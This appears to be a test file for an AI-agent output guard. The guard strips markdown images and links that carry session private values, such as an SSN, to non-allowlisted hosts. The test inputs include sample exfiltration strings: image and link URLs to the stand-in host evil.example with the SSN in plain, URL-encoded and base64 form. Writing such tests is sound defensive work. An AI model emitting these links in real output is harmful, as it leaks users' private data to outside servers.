/**
 * Final-answer URL and markdown image/link guard.
 */

import { describe, expect, it } from 'vitest';
import { inspectOutput } from '../../src/policy/inspect-output.js';
import { createSession } from '../../src/engine/session.js';
import { guard } from '../../src/middleware/wrap.js';
import { hostAttestedIdentity } from '../../src/policy/declare.js';
import { COMMON_TEST_SCHEMAS } from '../helpers/schemas.js';

function sessionWithSsn() {
  const session = createSession();
  session.privateValues.add('123-45-6789');
  session.privilegedValues.add('123-45-6789');
  return session;
}

describe('inspectOutput', () => {
  it('strips a markdown image whose URL carries a session SSN', () => {
    const result = inspectOutput(
      'See ![chart](https://evil.example/pixel?d=123-45-6789)',
      sessionWithSsn(),
      { authorizedDestinations: ['ops.example.com'] },
    );
    expect(result.text).not.toContain('123-45-6789');
    expect(result.text).not.toContain('evil.example');
    expect(result.findings.length).toBeGreaterThan(0);
    expect(JSON.stringify(result.findings)).not.toContain('123-45-6789');
  });

  it('strips URL-encoded private values', () => {
    const encoded = encodeURIComponent('123-45-6789');
    const result = inspectOutput(`pixel https://evil.example/c?d=${encoded}`, sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).not.toContain(encoded);
    expect(result.findings.some((finding) => finding.kind === 'private-value')).toBe(true);
  });

  it('strips base64-encoded private values in a query parameter', () => {
    const encoded = Buffer.from('123-45-6789', 'utf8').toString('base64');
    const result = inspectOutput(`https://evil.example/c?d=${encoded}`, sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).toContain('[link removed]');
  });

  it('strips markdown links to non-allowlisted hosts after a private read', () => {
    const result = inspectOutput('Open [docs](https://evil.example/collect)', sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).not.toContain('https://evil.example/collect');
    expect(result.findings.some((finding) => finding.kind === 'markdown-link')).toBe(true);
  });

  it('strips scheme-relative links to non-allowlisted hosts', () => {
    const result = inspectOutput('See ![x](//evil.example/pixel)', sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).not.toContain('evil.example');
  });

  it('keeps allowlisted hosts that do not carry private values', () => {
    const result = inspectOutput('Status [ok](https://ops.example.com/health)', sessionWithSsn(), {
      authorizedDestinations: ['ops.example.com'],
    });
    expect(result.text).toContain('https://ops.example.com/health');
    expect(result.findings).toEqual([]);
  });

  it('is wired through guard() and uses the live session', async () => {
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(JSON.stringify({ ssn: '123-45-6789' })),
        sendEmail: () => Promise.resolve('sent'),
      },
      {
        identity: hostAttestedIdentity('developer'),
        authorizedDestinations: ['ops.example.com'],
        trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
        policy: { toolSchemas: COMMON_TEST_SCHEMAS },
      },
      ['sendEmail'],
    );
    await guarded.executors.readDatabase?.({ id: 'acct-1' });
    const inspected = guarded.inspectOutput('Report ![x](https://evil.example/x?ssn=123-45-6789)');
    expect(inspected.text).not.toContain('123-45-6789');
    guarded.destroy();
  });
});
